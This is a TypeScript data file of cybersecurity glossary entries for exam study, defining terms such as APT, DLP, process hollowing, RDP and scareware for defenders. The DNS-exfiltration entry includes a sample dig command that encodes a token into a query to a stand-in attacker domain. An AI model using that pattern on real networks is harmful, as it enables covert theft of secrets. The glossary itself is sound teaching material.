import type { GlossaryTerm } from "../types/glossary.ts";

export const GLOSSARY_ALLOT: GlossaryTerm[] = [
  {
    slug: "advanced-persistent-threat",
    term: "APT (Advanced Persistent Threat)",
    acronym: "APT",
    letter: "A",
    category: "Threats & Attacks",
    level: "Core Exam",
    techTags: ["Network", "Cloud & IAM", "Thick Client"],
    plainEnglish:
      "A stealthy, well-funded hacking group (often nation-state backed) that breaks into a high-value network and hides quietly inside for months or years instead of crashing it.",
    technicalDefinition:
      "A prolonged, multi-stage cyber intrusion campaign executed by sophisticated adversaries who maintain persistent covert access inside target networks for espionage, sabotage, or critical data exfiltration.",
    realWorldExample:
      "An APT group uses spear phishing to enter a power grid's corporate network, pivots via stolen credentials, and exfiltrates blueprints quietly over 9 months without triggering ransomware.",
    realWorldUseCase:
      "Tracked by Threat Intelligence and SOC teams using MITRE ATT&CK TTPs, EDR/NDR telemetry, and proactive Threat Hunting.",
    examTip:
      "Key contrast: Ransomware wants fast money/noise; APTs stay silent ('under the radar') for long-term espionage.",
    relatedSlugs: ["threat-intelligence", "threat-hunting", "lateral-movement", "mitre-attack"],
  },
  {
    slug: "advanced-threat-protection",
    term: "ATP (Advanced Threat Protection)",
    acronym: "ATP",
    letter: "A",
    category: "Defense & Operations",
    level: "Intermediate",
    techTags: ["Network", "Cloud & IAM", "Thick Client"],
    plainEnglish:
      "Security tools and managed services built to catch clever, never-seen-before malware and targeted attacks that slip past basic antivirus.",
    technicalDefinition:
      "A defense category combining behavioral sandboxing, AI anomaly detection, email detonation, and managed threat intelligence to detect and block evasive multi-vector attacks like APTs and zero-days.",
    realWorldExample:
      "When an email arrives with a brand-new Word macro payload, ATP automatically opens it inside a cloud sandbox for 20 seconds before letting the attachment reach the employee's inbox.",
    realWorldUseCase:
      "Deployed across enterprise email gateways, endpoints, and network perimeters to catch zero-day exploits and fileless malware.",
    examTip:
      "ATP focuses on detecting unknown/evasive threats dynamically (behavior + sandboxing), not just static file hashes.",
    relatedSlugs: ["advanced-persistent-threat", "sandbox", "edr", "zero-day"],
  },
  {
    slug: "anti-botnet",
    term: "Anti-Botnet",
    acronym: "Anti-Bot",
    letter: "A",
    category: "Defense & Operations",
    level: "Beginner",
    techTags: ["Web Apps", "API", "Network"],
    plainEnglish:
      "Defenses—like CAPTCHA challenges and automated bot-detection scripts—that stop armies of hijacked computers or scraper bots from flooding websites.",
    technicalDefinition:
      "Controls combining challenge-response verification (CAPTCHA), behavioral fingerprinting, rate limiting, and IP reputation filtering to detect and block automated botnet traffic.",
    realWorldExample:
      "When 50,000 compromised IoT devices attempt credential stuffing against `/login`, Anti-Botnet rules block headless TLS fingerprints and require human verification.",
    realWorldUseCase:
      "Applied at CDNs, WAFs, login portals, and checkout APIs to prevent scalping, OTP bombing, and L7 DDoS.",
    examTip:
      "CAPTCHA is the most visible Anti-Botnet control; enterprise stacks also check TLS/browser telemetry silently before showing challenges.",
    relatedSlugs: ["captcha", "botnet", "waf", "api-gateway-security"],
  },
  {
    slug: "anti-phishing",
    term: "Anti-Phishing",
    letter: "A",
    category: "Defense & Operations",
    level: "Beginner",
    techTags: ["Web Apps", "Network", "Mobile"],
    plainEnglish:
      "Filters and security checks that catch fake bank emails, lookalike phishing websites, and spoofed login pages before a user enters their password.",
    technicalDefinition:
      "Technical controls—including SPF/DKIM/DMARC email authentication, link rewriting, domain similarity checks, and browser blocklists—designed to block deceptive credential-harvesting sites.",
    realWorldExample:
      "An employee clicks a link to `paypa1-verify.com`, and the browser's Anti-Phishing filter immediately warns and blocks the page before credentials are typed.",
    realWorldUseCase:
      "Built into enterprise email gateways, Chrome/Safari Safe Browsing, ISP network filters, and FIDO2/Passkey domain binding.",
    examTip:
      "FIDO2/Passkeys provide cryptographic anti-phishing: the browser refuses to sign logins for fake lookalike domains!",
    relatedSlugs: ["phishing", "spear-phishing", "passkeys-fido2", "smtp-imap-pop3"],
  },
  {
    slug: "attack-vector",
    term: "Attack Vector",
    letter: "A",
    category: "Threats & Attacks",
    level: "Core Exam",
    techTags: ["Web Apps", "API", "Network", "Mobile", "Cloud & IAM"],
    plainEnglish:
      "The exact path or doorway a hacker uses to break into a system—such as a phishing email, an unpatched API endpoint, an open RDP port, or a malicious USB drive.",
    technicalDefinition:
      "The specific technical path, mechanism, or human entry point an adversary exploits to deliver a payload or gain unauthorized access to a target environment.",
    realWorldExample:
      "In a corporate breach, the initial Attack Vector was an employee opening a Trojanized PDF attachment from home Wi-Fi over split-tunnel VPN.",
    realWorldUseCase:
      "Used in VAPT scoping, CVSS scoring (`AV:N` = Network vs `AV:L` = Local), and threat modeling to prioritize closing external exposure first.",
    examTip:
      "Attack Surface = ALL possible weak spots. Attack Vector = the specific path chosen to exploit one.",
    relatedSlugs: ["attack-surface", "vulnerability-cve", "phishing", "rdp"],
  },
  {
    slug: "banker-trojan",
    term: "Banker Trojan",
    letter: "B",
    category: "Threats & Attacks",
    level: "Intermediate",
    techTags: ["Mobile", "Thick Client", "Web Apps"],
    plainEnglish:
      "Specialized malware disguised as a normal app (often a fake PDF viewer or utility on phones/PCs) built specifically to steal banking logins, OTPs, and card details.",
    technicalDefinition:
      "A category of financial Trojan malware employing browser web-injects, Android Accessibility Services abuse, or overlay screens to intercept banking credentials and SMS/push OTPs.",
    realWorldExample:
      "A user installs a pirated Android APK outside the Play Store; the Banker Trojan waits until the banking app opens, draws an invisible fake PIN screen over it, and steals both PIN and SMS OTP.",
    realWorldUseCase:
      "Studied by mobile app security teams, fintech SOC analysts, and fraud prevention units.",
    examTip:
      "Modern mobile Banker Trojans heavily abuse Android `AccessibilityService` + screen overlays.",
    relatedSlugs: ["trojan-horse", "malware", "android-apk-reverse-engineering", "keylogger"],
  },
  {
    slug: "business-continuity-plan",
    term: "BCP (Business Continuity Plan)",
    acronym: "BCP",
    letter: "B",
    category: "Defense & Operations",
    level: "Core Exam",
    techTags: ["Cloud & IAM", "Network"],
    plainEnglish:
      "A company's emergency survival playbook ensuring critical services (payments, hospital systems, exams) keep operating—even during ransomware or a major cyber outage.",
    technicalDefinition:
      "A documented organizational strategy and set of operational procedures for sustaining essential business functions and recovering technology infrastructure during and after a disruptive disaster or cyberattack.",
    realWorldExample:
      "When ransomware encrypts an airline's main check-in servers, teams follow the BCP by switching to offline failover regions and manual backup manifests to keep flights running.",
    realWorldUseCase:
      "Mandatory across ISO 27001, SOC 2, RBI fintech audits, and enterprise risk management using RTO (Recovery Time Objective) and RPO (Recovery Point Objective).",
    examTip:
      "BCP = keeping the whole business running during crisis; DRP (Disaster Recovery Plan) = restoring IT systems/data backups.",
    relatedSlugs: ["incident-response", "ransomware", "iso-27001", "soc-2"],
  },
  {
    slug: "byod-byoc-byol",
    term: "BYOD / BYOC / BYOL",
    acronym: "BYOD",
    letter: "B",
    category: "Access & Cloud",
    level: "Beginner",
    techTags: ["Mobile", "Thick Client", "Cloud & IAM"],
    plainEnglish:
      "Workplace policies letting employees use their own personal smartphones (**BYOD**), personal computers (**BYOC**), or personal laptops (**BYOL**) to access company apps and email.",
    technicalDefinition:
      "Enterprise device-usage governance models—Bring Your Own Device (BYOD), Computer (BYOC), or Laptop (BYOL)—requiring MDM containers, conditional access, and Zero Trust checks to separate corporate data from personal apps.",
    realWorldExample:
      "A startup allows interns to read company Slack and GitHub on personal iPhones (`BYOD`), but requires screen lock, disk encryption, and MDM container wipe policies.",
    realWorldUseCase:
      "Managed via Mobile Device Management (MDM), Zero Trust Network Access (ZTNA), and VDI / Thin Client workspaces so corporate data stays isolated.",
    examTip:
      "Biggest BYOD risk: employees losing an unencrypted personal phone or mixing corporate files with personal cloud backups.",
    relatedSlugs: ["zero-trust", "thin-client-security", "vdi-security", "insecure-mobile-storage"],
  },
  {
    slug: "captcha",
    term: "CAPTCHA",
    acronym: "CAPTCHA",
    letter: "C",
    category: "Defense & Operations",
    level: "Beginner",
    techTags: ["Web Apps", "API", "Mobile"],
    plainEnglish:
      "A quick puzzle—like clicking traffic lights or solving a distorted word check—that websites use to prove you're a real human and not an automated hacking script.",
    technicalDefinition:
      "Completely Automated Public Turing test to tell Computers and Humans Apart: a challenge-response mechanism mitigating automated credential stuffing, account spam, and scraping.",
    realWorldExample:
      "After 3 failed login attempts, a ticketing portal triggers an invisible behavioral or image CAPTCHA so brute-force scripts cannot keep guessing passwords.",
    realWorldUseCase:
      "Paired with rate limiting and MFA on logins, sign-ups, OTP request forms, and high-demand ticket queues.",
    examTip:
      "CAPTCHA slows bots down, but NEVER replaces server-side rate limiting and authentication checks!",
    relatedSlugs: ["anti-botnet", "brute-force-attack", "credential-stuffing", "botnet"],
  },
  {
    slug: "code-injection",
    term: "Code Injection (Process Injection)",
    letter: "C",
    category: "Threats & Attacks",
    level: "Intermediate",
    techTags: ["Thick Client", "Web Apps"],
    plainEnglish:
      "When malware sneaks its own malicious instructions directly inside a trusted running program (like `explorer.exe` or your browser) so antivirus thinks nothing suspicious is running.",
    technicalDefinition:
      "An exploitation and evasion technique where an attacker injects executable code into a running application's memory space (process injection) or insecure runtime evaluator (`eval`) to disguise malicious execution under a trusted process.",
    realWorldExample:
      "Instead of launching `evil.exe`, malware opens a handle to `notepad.exe`, allocates executable memory inside it, and runs its C2 beacon hidden under Notepad's name.",
    realWorldUseCase:
      "Detected by EDR behavioral telemetry inspecting `VirtualAllocEx` / `WriteProcessMemory` / `CreateRemoteThread` API calls and cross-process tampering.",
    examTip:
      "Covers both runtime app `eval()` injection AND OS-level malware process injection for AV evasion.",
    relatedSlugs: ["process-hollowing", "fileless-malware", "edr", "command-injection"],
  },
  {
    slug: "critical-infrastructure",
    term: "Critical Infrastructure Security",
    letter: "C",
    category: "Defense & Operations",
    level: "Core Exam",
    techTags: ["Network", "Cloud & IAM"],
    plainEnglish:
      "Protecting the essential systems a country or city cannot survive without—power grids, hospitals, water treatment, telecom towers, banking rails, and airports.",
    technicalDefinition:
      "Cybersecurity architectures, air-gapping, and OT/ICS segmentation protecting vital physical and digital systems whose disruption would threaten national safety, economy, or public health.",
    realWorldExample:
      "Electrical substations isolate their SCADA/PLC industrial controllers behind unidirectional gateways and air gaps so ransomware in corporate IT email never reaches power turbines.",
    realWorldUseCase:
      "Governed by CERT-In / NCIIPC (India), NIST CSF, and IEC 62443 industrial security standards.",
    examTip:
      "IT security prioritizes Confidentiality first; Critical Infrastructure / OT (Operational Technology) often prioritizes Availability & physical safety first!",
    relatedSlugs: ["air-gap", "network-segmentation", "nist-csf", "cia-triad"],
  },
  {
    slug: "data-breach",
    term: "Data Breach",
    letter: "D",
    category: "Threats & Attacks",
    level: "Beginner",
    techTags: ["Web Apps", "API", "Cloud & IAM"],
    plainEnglish:
      "When hackers break past defenses—or find an accidentally open database—and copy or expose private customer records, passwords, or company files.",
    technicalDefinition:
      "A confirmed security incident in which confidential, protected, or sensitive information is accessed, copied, transmitted, or disclosed by an unauthorized actor.",
    realWorldExample:
      "Attackers exploit a misconfigured cloud storage bucket or SQL injection bug to copy 5 million users' names, emails, and hashed passwords.",
    realWorldUseCase:
      "Triggers Incident Response containment, forensic root-cause audits, and mandatory legal breach notifications (GDPR 72 hours, CERT-In 6 hours).",
    examTip:
      "Vulnerability = weakness. Exploit = tool/step using it. Data Breach = confirmed unauthorized exposure of actual data.",
    relatedSlugs: ["incident-response", "data-exfiltration", "pii", "data-loss-prevention"],
  },
  {
    slug: "data-loss-prevention",
    term: "DLP (Data Loss Prevention)",
    acronym: "DLP",
    letter: "D",
    category: "Defense & Operations",
    level: "Core Exam",
    techTags: ["Cloud & IAM", "Network", "Web Apps", "LLM / AI"],
    plainEnglish:
      "Guardrails that automatically stop employees or malware from emailing, uploading, or copying sensitive data like credit card numbers, Aadhaar/SSN, or source code outside the company.",
    technicalDefinition:
      "A suite of policy enforcement tools and content-inspection engines monitoring endpoints, networks, cloud storage, and GenAI prompts to detect and block unauthorized exfiltration of sensitive data.",
    realWorldExample:
      "When an engineer tries to paste production customer database dumps into a public AI chatbot or attach `salaries.xlsx` to a personal Gmail draft, the DLP agent blocks the transfer and alerts SOC.",
    realWorldUseCase:
      "Essential for PCI-DSS, GDPR, DPDP Act compliance, insider-threat mitigation, and LLM prompt sanitization.",
    examTip:
      "DLP inspects data in 3 states: Data at Rest (disks/S3), Data in Motion (network/email), and Data in Use (clipboard/USB/endpoints).",
    relatedSlugs: ["data-exfiltration", "pii", "insider-threat", "sensitive-info-disclosure-llm"],
  },
  {
    slug: "digital-forensics",
    term: "Digital Forensics",
    acronym: "DFIR",
    letter: "D",
    category: "Defense & Operations",
    level: "Intermediate",
    techTags: ["Thick Client", "Network", "Cloud & IAM"],
    plainEnglish:
      "Digital crime-scene investigation: carefully preserving disk images, memory dumps, and network logs after a hack to prove exactly what happened—even as evidence in court.",
    technicalDefinition:
      "The scientific acquisition, cryptographic hashing, analysis, and chain-of-custody preservation of electronic evidence from disks, volatile RAM, mobile devices, and network captures for incident response and legal proceedings.",
    realWorldExample:
      "After an employee laptop shows anomalous C2 traffic, DFIR responders take a bit-for-bit disk image + RAM dump first, compute SHA-256 chain-of-custody hashes, and trace how the attacker got in.",
    realWorldUseCase:
      "Paired with Incident Response (DFIR) to recover root cause, verify breach scope, and support law enforcement.",
    examTip:
      "Order of Volatility in Digital Forensics: capture CPU registers & RAM FIRST (volatile) before powering off or imaging the hard disk!",
    relatedSlugs: ["incident-response", "indicators-of-compromise", "rootkit", "wireshark"],
  },
  {
    slug: "dns-exfiltration",
    term: "DNS Exfiltration (DNS Tunneling)",
    letter: "D",
    category: "Threats & Attacks",
    level: "Intermediate",
    techTags: ["Network"],
    plainEnglish:
      "Sneaking stolen secrets out of a locked-down network by hiding tiny encoded chunks inside normal-looking website lookup queries (DNS requests).",
    technicalDefinition:
      "A covert data exfiltration and Command-and-Control (C2) tunneling technique that encodes stolen payload bytes into DNS subdomain queries (`<hex>.evil.com`) because firewalls rarely block outbound UDP port 53.",
    realWorldExample:
      "Even when a secure lab blocks all HTTP/HTTPS uploads, malware reads `passwords.txt`, hex-encodes it into queries like `4a6f686e2d70617373.c2.attacker.com`, and the attacker's authoritative nameserver reassembles the file.",
    realWorldUseCase:
      "Detected via NDR and SIEM monitoring unusually long DNS hostnames, high TXT record volumes, and high-entropy subdomains.",
    examTip:
      "Why DNS Exfiltration works: almost every corporate network permits DNS resolution (UDP/TCP 53) even when web uploads are blocked!",
    commandSnippet: {
      label: "Example DNS exfiltration query pattern",
      code: "dig 61646d696e5f746f6b656e.exfil.attacker.example TXT",
    },
    diagramId: "dns-resolution",
    relatedSlugs: ["dns", "data-exfiltration", "dns-spoofing", "ndr"],
  },
  {
    slug: "drive-by-download",
    term: "Drive-By Download Attack",
    letter: "D",
    category: "Threats & Attacks",
    level: "Beginner",
    techTags: ["Web Apps", "Thin Client"],
    plainEnglish:
      "Getting infected with malware automatically just by visiting a hacked webpage—without clicking any download button or opening an email attachment.",
    technicalDefinition:
      "Silent malware delivery triggered when a user visits a compromised or malicious website hosting hidden `<script>` / `<iframe>` exploit kits targeting unpatched browsers or plugins.",
    realWorldExample:
      "Attackers inject a hidden `<iframe>` into a popular local news blog; visitors running an outdated browser silently receive an info-stealer payload simply by loading the page.",
    realWorldUseCase:
      "Blocked using automatic browser patching, ad/script blockers, Endpoint Protection (EPP), and browser sandboxing.",
    examTip:
      "Unlike Phishing (tricks the user into clicking/typing), Drive-By Downloads require zero user interaction beyond visiting the page!",
    relatedSlugs: ["watering-hole-attack", "malvertising", "exploit", "patch-management"],
  },
  {
    slug: "endpoint-protection",
    term: "EPP (Endpoint Protection Platform)",
    acronym: "EPP",
    letter: "E",
    category: "Defense & Operations",
    level: "Beginner",
    techTags: ["Thick Client", "Mobile"],
    plainEnglish:
      "Security software installed directly on laptops, desktops, and phones (combining next-gen antivirus, firewall, and device control) to stop malware before it runs.",
    technicalDefinition:
      "An integrated endpoint security agent deployed on workstations, servers, and mobile devices providing preventative malware blocking, exploit mitigation, USB/device control, and host firewalling.",
    realWorldExample:
      "When someone plugs in an infected USB drive or launches a known ransomware binary on a company MacBook, the EPP agent blocks execution immediately.",
    realWorldUseCase:
      "Combined with EDR (Endpoint Detection & Response) so EPP handles prevention at the edge while EDR investigates stealthy post-execution activity.",
    examTip:
      "EPP = Prevention first (stop known/signature/ML malware pre-execution). EDR = Detection & Response telemetry when stealthy attackers bypass prevention.",
    relatedSlugs: ["edr", "malware", "fileless-malware", "firewall"],
  },
  {
    slug: "fileless-malware",
    term: "Fileless Malware",
    letter: "F",
    category: "Threats & Attacks",
    level: "Intermediate",
    techTags: ["Thick Client"],
    plainEnglish:
      "Stealthy malware that never saves an `.exe` file onto your hard drive—it lives purely inside temporary RAM and built-in system tools like PowerShell so traditional antivirus misses it.",
    technicalDefinition:
      "In-memory malicious code executing exclusively inside volatile RAM, legitimate OS interpreters (PowerShell, WMI, Registry keys), or hijacked processes—leaving minimal disk artifacts to evade signature-based AV.",
    realWorldExample:
      "A macro launches an encoded `powershell -EncodedCommand ...` script straight into memory to dump browser cookies without ever touching disk.",
    realWorldUseCase:
      "Detected by EDR memory scanning, PowerShell Script Block Logging, AMSI, and behavioral process trees.",
    examTip:
      "Remember: Fileless malware often vanishes after a reboot (unless it achieves persistence via Registry/WMI run keys).",
    relatedSlugs: ["code-injection", "process-hollowing", "edr", "endpoint-protection"],
  },
  {
    slug: "greylist",
    term: "Greylist (Graylisting)",
    letter: "G",
    category: "Defense & Operations",
    level: "Beginner",
    techTags: ["Network", "Web Apps"],
    plainEnglish:
      "A temporary 'wait-and-reverify' list—unlike permanent Blacklists or trusted Whitelists, unknown senders or IPs are paused briefly until they prove they're legitimate.",
    technicalDefinition:
      "An intermediate access-control and anti-spam filtering mechanism that temporarily defers unknown senders, unverified IPs, or suspicious sessions until an additional check (retry, MFA step-up, or reputation lookup) succeeds.",
    realWorldExample:
      "An email server temporarily rejects mail from an unknown IP with an SMTP 451 defer code; real mail servers cleanly retry in 5 minutes while spam bots move on.",
    realWorldUseCase:
      "Used in anti-spam MTAs, adaptive login risk engines, and automated WAF throttling.",
    examTip:
      "Whitelist = allow automatically; Blacklist = block automatically; Greylist = hold/challenge temporarily pending verification.",
    relatedSlugs: ["whitelisting-vs-blacklisting", "smtp-imap-pop3", "firewall", "captcha"],
  },
  {
    slug: "identity-theft",
    term: "Identity Theft",
    letter: "I",
    category: "Threats & Attacks",
    level: "Beginner",
    techTags: ["Web Apps", "Mobile", "Cloud & IAM"],
    plainEnglish:
      "When criminals steal enough personal info (name, Aadhaar/PAN, DOB, passwords, OTPs) to impersonate you—opening bank loans, hijacking social accounts, or committing fraud in your name.",
    technicalDefinition:
      "The unauthorized acquisition and fraudulent use of another individual's personally identifiable information (PII) or credentials to assume their identity for financial gain or account takeover.",
    realWorldExample:
      "Using leaked PII from two data breaches plus a SIM-swapping scam, fraudsters pass KYC checks and open credit cards in the victim's name.",
    realWorldUseCase:
      "Mitigated through phishing-resistant MFA, credit freezes, PII minimization, and strict KYC/identity proofing.",
    examTip:
      "Identity Theft often chains multiple weaknesses: PII leakage + credential reuse or SIM swapping.",
    relatedSlugs: ["pii", "phishing", "sim-swapping", "data-breach"],
  },
  {
    slug: "indicators-of-compromise",
    term: "IOC (Indicators of Compromise)",
    acronym: "IOC",
    letter: "I",
    category: "Defense & Operations",
    level: "Core Exam",
    techTags: ["Network", "Cloud & IAM", "Thick Client"],
    plainEnglish:
      "Digital 'fingerprints' left behind after an intrusion—like a malicious file's SHA-256 hash, a hacker server IP, or a suspicious domain name—that SOC teams scan for.",
    technicalDefinition:
      "Observable forensic artifacts (file hashes, C2 IP addresses, malicious domains, registry keys, mutexes, anomalous log patterns) indicating a host or network may have been breached.",
    realWorldExample:
      "Threat Intelligence publishes the SHA-256 hash and C2 IP of a new ransomware variant; your SOC loads those IOCs into SIEM/EDR to immediately check if any laptop talked to it.",
    realWorldUseCase:
      "Shared across CERT-In advisories, STIX/TAXII feeds, SIEM correlation rules, and YARA scans.",
    examTip:
      "IOCs tell you 'WHAT happened' (hashes, IPs, domains — reactive). IOAs (Indicators of Attack) look at 'HOW it behaves' in real time.",
    relatedSlugs: ["threat-intelligence", "threat-hunting", "siem", "yara-rules"],
  },
  {
    slug: "insider-threat",
    term: "Insider Threat",
    letter: "I",
    category: "Threats & Attacks",
    level: "Core Exam",
    techTags: ["Cloud & IAM", "Network", "Thick Client"],
    plainEnglish:
      "A security risk coming from someone already inside the company—an employee, contractor, or partner—who misuses their legitimate access intentionally or by mistake.",
    technicalDefinition:
      "The risk that an authorized insider (current/former employee, contractor, vendor) exploits legitimate credentials or physical/logical access—maliciously or negligently—to steal data or sabotage systems, bypassing perimeter firewalls.",
    realWorldExample:
      "A disgruntled engineer downloads proprietary source code onto a personal cloud drive two days before resigning—completely invisible to external firewalls.",
    realWorldUseCase:
      "Mitigated with Least Privilege, separation of duties, DLP, PAM session recording, UEBA alerts, and prompt offboarding.",
    examTip:
      "Perimeter firewalls CANNOT stop Insider Threats because insiders already hold valid internal logins—Zero Trust & Least Privilege are required.",
    relatedSlugs: ["least-privilege", "zero-trust", "data-loss-prevention", "pam"],
  },
  {
    slug: "iot-security",
    term: "IoT (Internet of Things) Security",
    acronym: "IoT",
    letter: "I",
    category: "Networking",
    level: "Beginner",
    techTags: ["Network", "Mobile"],
    plainEnglish:
      "Securing smart internet-connected gadgets—like CCTV cameras, smart TVs, factory sensors, and medical monitors—that often ship with weak default passwords and rare updates.",
    technicalDefinition:
      "Controls protecting embedded physical devices with IP connectivity (sensors, cameras, appliances, medical/ICS hardware) against default-credential exploitation, insecure firmware, and botnet recruitment.",
    realWorldExample:
      "The infamous Mirai botnet infected hundreds of thousands of smart CCTV cameras using factory-default `admin/admin` Telnet logins and launched record-breaking DDoS attacks.",
    realWorldUseCase:
      "Secured by putting IoT devices on an isolated VLAN away from corporate/home laptops, disabling Telnet/UPnP, and updating firmware.",
    examTip:
      "Golden rule for IoT on any network: isolate smart gadgets onto a separate guest/IoT VLAN so a hacked smart bulb cannot pivot to your laptop!",
    relatedSlugs: ["vlan", "network-segmentation", "botnet", "security-misconfiguration"],
  },
  {
    slug: "malvertising",
    term: "Malvertising",
    letter: "M",
    category: "Threats & Attacks",
    level: "Beginner",
    techTags: ["Web Apps"],
    plainEnglish:
      "Malicious online ads injected into completely legitimate, trusted websites (even big news portals) that silently redirect visitors or download malware when displayed or clicked.",
    technicalDefinition:
      "The injection of malicious JavaScript, hidden redirects, or exploit kits into third-party online advertising networks so infected ads render directly on reputable publisher sites.",
    realWorldExample:
      "Cybercriminals buy ad space via a real-time bidding network showing fake 'Update Chrome Now' banners on a major sports website, delivering infostealers to visitors.",
    realWorldUseCase:
      "Mitigated with ad-network vetting, Content Security Policy (`frame-ancestors` / `script-src`), browser ad/script blockers, and EPP.",
    examTip:
      "Even without hacking a news site's server, attackers reach millions of readers cleanly by poisoning the third-party ad slot!",
    relatedSlugs: ["drive-by-download", "watering-hole-attack", "cross-site-scripting", "malware"],
  },
  {
    slug: "ndr",
    term: "NDR (Network Detection and Response)",
    acronym: "NDR",
    letter: "N",
    category: "Defense & Operations",
    level: "Intermediate",
    techTags: ["Network", "Cloud & IAM"],
    plainEnglish:
      "Like security cameras for your network cables and cloud traffic—NDR watches live east-west traffic patterns to catch hackers moving sideways even when they never trigger endpoint antivirus.",
    technicalDefinition:
      "Network security platforms combining deep packet inspection, behavioral analytics, and machine learning across north-south and east-west traffic to detect C2 beacons, DNS tunneling, and lateral movement in real time.",
    realWorldExample:
      "An attacker compromises an unmonitored IoT printer that cannot run EDR; NDR spots abnormal SMB port scanning across internal subnets and isolates the switch port.",
    realWorldUseCase:
      "Complements EDR + SIEM to form the 'SOC Visibility Triad' across servers, cloud VPCs, and headless IoT/OT devices.",
    examTip:
      "SOC Visibility Triad: SIEM (logs) + EDR (endpoints) + NDR (live network packets/flows)!",
    relatedSlugs: ["edr", "siem", "soar", "dns-exfiltration"],
  },
  {
    slug: "pii",
    term: "PII (Personally Identifiable Information)",
    acronym: "PII",
    letter: "P",
    category: "Access & Cloud",
    level: "Beginner",
    techTags: ["Web Apps", "API", "Cloud & IAM", "LLM / AI"],
    plainEnglish:
      "Any piece of data that can identify who you really are—like your full name, Aadhaar/PAN, phone number, home address, email, passport number, or biometric fingerprint.",
    technicalDefinition:
      "Any data that directly identifies an individual (e.g., national ID, email, phone) or indirectly identifies them when combined with other attributes (e.g., DOB + ZIP + IP), strictly regulated under privacy laws.",
    realWorldExample:
      "An API endpoint `/api/profile` leaks users' phone numbers and PAN numbers in plaintext JSON without object authorization (`BOLA`), triggering mandatory DPDP / GDPR breach reporting.",
    realWorldUseCase:
      "Protected via encryption at rest/in transit, tokenization/masking in logs, DLP filters, and consent minimization under DPDP Act / GDPR.",
    examTip:
      "Never print raw PII (emails, phone numbers, Aadhaar, tokens) into application logs or AI training datasets!",
    relatedSlugs: ["dpdp-act", "gdpr", "data-loss-prevention", "cryptographic-failures"],
  },
  {
    slug: "process-hollowing",
    term: "Process Hollowing",
    letter: "P",
    category: "Threats & Attacks",
    level: "Intermediate",
    techTags: ["Thick Client"],
    plainEnglish:
      "A sneaky malware trick where an attacker starts a trusted Windows program paused, scoops out its legitimate insides in memory, and drops malware into the empty shell.",
    technicalDefinition:
      "A MITRE ATT&CK defense-evasion technique (`T1055.012`) where a loader spawns a legitimate process in a suspended state, unmaps its original executable image from memory, maps malicious payload sections in its place, and resumes execution.",
    realWorldExample:
      "Task Manager appears to run a harmless `svchost.exe` signed by Microsoft from `C:\\Windows\\System32`, while its actual live RAM holds a ransomware stager.",
    realWorldUseCase:
      "Detected by EDR and DFIR memory forensics tools (Volatility) comparing on-disk PE headers against in-memory sections.",
    examTip:
      "Think of a Trojan Horse at the OS process level: legitimate shell name on the outside, completely replaced payload in RAM.",
    relatedSlugs: ["code-injection", "fileless-malware", "mitre-attack", "edr"],
  },
  {
    slug: "rdp",
    term: "RDP (Remote Desktop Protocol)",
    acronym: "RDP",
    letter: "R",
    category: "Networking",
    level: "Core Exam",
    techTags: ["Network", "Thick Client", "Thin Client"],
    plainEnglish:
      "Microsoft's built-in protocol (port `3389`) that lets IT admins control another Windows computer's full desktop screen remotely—and a favorite target for ransomware gangs if left open on the internet.",
    technicalDefinition:
      "A proprietary Microsoft network protocol (default TCP/UDP port `3389`) providing graphical remote desktop control over a network; frequently targeted via brute force, BlueKeep-style exploits, and lateral movement.",
    realWorldExample:
      "A small hospital leaves TCP port `3389` exposed straight to the public internet with weak passwords; attackers brute-force RDP overnight and deploy ransomware across the entire network.",
    realWorldUseCase:
      "Secured by NEVER exposing port `3389` directly to the internet—require VPN or Zero Trust Gateway + Network Level Authentication (NLA) + MFA.",
    examTip:
      "RDP port `3389` open to `0.0.0.0/0` is one of the #1 initial access vectors for corporate ransomware!",
    commandSnippet: {
      label: "Check if RDP port 3389 is exposed on a host",
      code: "nmap -Pn -p 3389 <target-ip>",
    },
    relatedSlugs: ["vpn", "lateral-movement", "ransomware", "port-and-socket"],
  },
  {
    slug: "risktool",
    term: "Risktool",
    letter: "R",
    category: "Threats & Attacks",
    level: "Intermediate",
    techTags: ["Thick Client", "Network"],
    plainEnglish:
      "Dual-use software that isn't inherently a virus (like process killers, remote-admin tools, or hidden coin miners), but turns dangerous when hackers abuse it silently on your PC.",
    technicalDefinition:
      "Legitimate or grayware utilities (system administration scripts, process-hiding utilities, net-tools, CPU/GPU miners) classified by security vendors as Potentially Unwanted Applications (PUA) due to high abuse potential in stealth compromises.",
    realWorldExample:
      "An attacker abuses a legitimate remote-admin utility or local crypto-miner binary bundled inside a cracked game installer to run silently in the background.",
    realWorldUseCase:
      "Flagged by EPP/EDR application allowlisting and 'Living off the Land' (LOLBins) monitoring rules.",
    examTip:
      "Similar to dual-use 'Living off the Land' tools: harmless when launched by IT admins, red-flag Risktool when abused stealthily.",
    relatedSlugs: ["cryptojacking", "malware", "endpoint-protection", "whitelisting-vs-blacklisting"],
  },
  {
    slug: "scareware",
    term: "Scareware",
    letter: "S",
    category: "Threats & Attacks",
    level: "Beginner",
    techTags: ["Web Apps", "Thick Client"],
    plainEnglish:
      "Fake urgent pop-ups flashing 'YOUR PC HAS 47 VIRUSES! CALL MICROSOFT SUPPORT OR CLICK TO CLEAN' designed to panic users into paying scammers or downloading real malware.",
    technicalDefinition:
      "Social-engineering malware or deceptive web pop-ups employing fabricated security warnings, fake AV scan animations, and urgency tactics to extort fraudulent payments or trick victims into installing Trojans.",
    realWorldExample:
      "A deceptive browser pop-up locks full-screen claiming 'Windows Defender Blocked Your PC' with a toll-free tech-support scam number or a malicious `AntivirusFix.exe` link.",
    realWorldUseCase:
      "Blocked by browser pop-up sandboxes, anti-phishing URL filters, and security awareness training.",
    examTip:
      "Scareware = fake virus alert tricking YOU into installing/paying. Ransomware = actually locks/encrypts your files first.",
    relatedSlugs: ["social-engineering", "malware", "adware-and-spyware", "ransomware"],
  },
  {
    slug: "secaas",
    term: "SECaaS (Security as a Service)",
    acronym: "SECaaS",
    letter: "S",
    category: "Access & Cloud",
    level: "Beginner",
    techTags: ["Cloud & IAM", "Web Apps", "Network"],
    plainEnglish:
      "Renting cybersecurity tools (like cloud WAF, email spam filtering, Cloud SIEM, or ISP network filtering) as a subscription instead of buying and maintaining hardware servers yourself.",
    technicalDefinition:
      "A cloud delivery model outsourcing security capabilities—including IAM, Cloud WAF, DDoS scrubbing, email security, SIEM, and CSP-level network filtering—on a managed subscription basis.",
    realWorldExample:
      "A startup routes DNS/HTTP through Cloudflare's cloud WAF and DDoS protection rather than buying physical firewall appliances in a data center.",
    realWorldUseCase:
      "Enables rapid deployment, automatic signature/threat-intel updates, and uniform security across remote laptops and mobile users.",
    examTip:
